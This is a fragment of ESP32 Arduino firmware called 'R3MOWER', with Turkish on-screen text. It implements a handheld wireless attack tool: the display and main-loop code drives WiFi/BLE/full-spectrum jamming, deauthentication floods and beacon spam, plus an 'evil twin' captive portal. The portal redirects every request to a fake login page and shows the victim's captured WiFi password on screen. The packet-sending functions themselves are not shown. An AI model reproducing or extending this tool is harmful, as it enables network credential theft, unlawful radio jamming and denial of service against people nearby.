    display.setCursor(6, 27); display.print(jammerTypeIndex == 1 ? "> WiFi" : "  WiFi");
    display.setCursor(6, 39); display.print(jammerTypeIndex == 2 ? "> BLE" : "  BLE");
    display.setCursor(6, 51); display.print(jammerTypeIndex == 3 ? "> FULL Spectrum" : "  FULL Spectrum");
  }
  else if (currentState == JAMMER_READY) {
    display.setCursor(15, 20); display.print(F("BLE Jammer Hazir"));
    display.drawRect(10, 38, 108, 20, WHITE);
    display.setCursor(16, 44); display.print(F("[ SALDIRI BASLAT ]"));
  }
  else if (currentState == JAMMER_RUNNING) {
    display.drawRect(2, 12, 124, 50, WHITE);
    display.setCursor(15, 16); display.print(F("JAMMER AKTIF"));
    display.setCursor(6, 28); display.print(F("Mod: "));
    display.print(jammer_mode);
    display.setCursor(6, 40); display.print(F("Kanal: "));
    display.print(current_channel);
    display.setCursor(6, 54); display.print(F("Durdur: Uzun bas"));
  }
  else if (currentState == EVIL_TWIN_RUNNING) {
    display.drawRect(2, 12, 124, 50, WHITE);
    display.setCursor(6, 15); display.print(F("EVIL TWIN + DEAUTH"));
    display.setCursor(6, 26); display.print(currentEvilTwinSSID);
    display.setCursor(6, 38); display.print(F("Sifre:"));
    display.setCursor(42, 38); display.print(lastCapturedPassword);
    display.setCursor(6, 52); display.print(F("Durdur: Uzun bas"));
  }
  else if (currentState == DEAUTH_RUNNING) {
    display.drawRect(2, 12, 124, 50, WHITE);
    display.setCursor(15, 16); display.print(F("DEAUTH AKTIF"));
    display.setCursor(6, 28); display.print(selectedNetwork.ssid);
    display.setCursor(6, 40); display.print(F("Gonderilen: "));
    display.print(eliminated_stations);
    display.setCursor(6, 54); display.print(F("Durdur: Uzun bas"));
  }
  else if (currentState == BEACON_SPAM_RUNNING) {
    display.drawRect(2, 12, 124, 50, WHITE);
    display.setCursor(15, 16); display.print(F("BEACON SPAM AKTIF"));
    display.setCursor(6, 28); display.print(F("Paketler Gidiyor.."));
    display.setCursor(6, 40); display.print(F("Sayac: "));
    display.print(beaconPacketCounter);
    display.setCursor(6, 54); display.print(F("Durdur: Uzun bas"));
  }

  display.display();
}

// === SETUP VE LOOP ===
void setup() {
  Serial.begin(115200);
  SPIFFS.begin(true);

  pinMode(BTN_NEXT, INPUT_PULLUP);
  pinMode(BTN_ENTER, INPUT_PULLUP);
  pinMode(BUZZER_PIN, OUTPUT);

  Wire.begin(21, 22);

  if (!display.begin(SSD1306_SWITCHCAPVCC, 0x3C)) {
    while (1);
  }

  for (int i = 0; i < 32; i++) {
    emptySsidBuffer[i] = ' ';
  }

  WiFi.mode(WIFI_STA);
  WiFi.disconnect(true, true);
  delay(100);

  wifi_country_t country = {"CN", 1, 13, WIFI_COUNTRY_POLICY_AUTO};
  esp_wifi_set_country(&country);

  webServer.on("/", []() {
    if (!hotspotActive) {
      webServer.send(200, "text/plain", "R3MOWER Standby");
      return;
    }
    webServer.send(200, "text/html", generateEvilTwinPage());
  });
  webServer.on("/submit", HTTP_POST, processCaptivePortalLogin);
  webServer.on("/success", handleSuccess);
  webServer.onNotFound([]() {
    if (!hotspotActive) {
      webServer.send(404, "text/plain", "Not Found");
      return;
    }
    webServer.sendHeader("Location", String("http://") + apIP.toString() + "/", true);
    webServer.send(302, "text/plain", "");
  });

  webServer.begin();
  playSoundStart();

  display.clearDisplay();
  display.setTextSize(2);
  display.setTextColor(WHITE);
  display.setCursor(18, 25);
  display.println(F("R3MOWER"));
  display.display();
  delay(1500);

  performScan();
  lastScan = millis();
  lastActivityTime = millis();
}

void loop() {
  if (hotspotActive) {
    dnsServer.processNextRequest();
  }
  webServer.handleClient();
  handleButtons();

  if (!isSleeping && (millis() - lastActivityTime > 20000)) {
    isSleeping = true;
    display.ssd1306_command(SSD1306_DISPLAYOFF);
  }

  if (!isSleeping) {
    if (currentState == JAMMER_RUNNING) {
      for (int i = 0; i < 100; i++) {
        runCurrentModeFast();
      }
      updateDisplay();
      yield();
    }
    else if (currentState == BEACON_SPAM_RUNNING) {
      runBeaconSpamTick();
      updateDisplay();
    }
    else {
      updateDisplay();
    }
  }

  if (hotspotActive == false && deauthActive == false && beaconSpamActive == false && millis() - lastScan > SCAN_INTERVAL) {
    performScan();
    lastScan = millis();
  }
}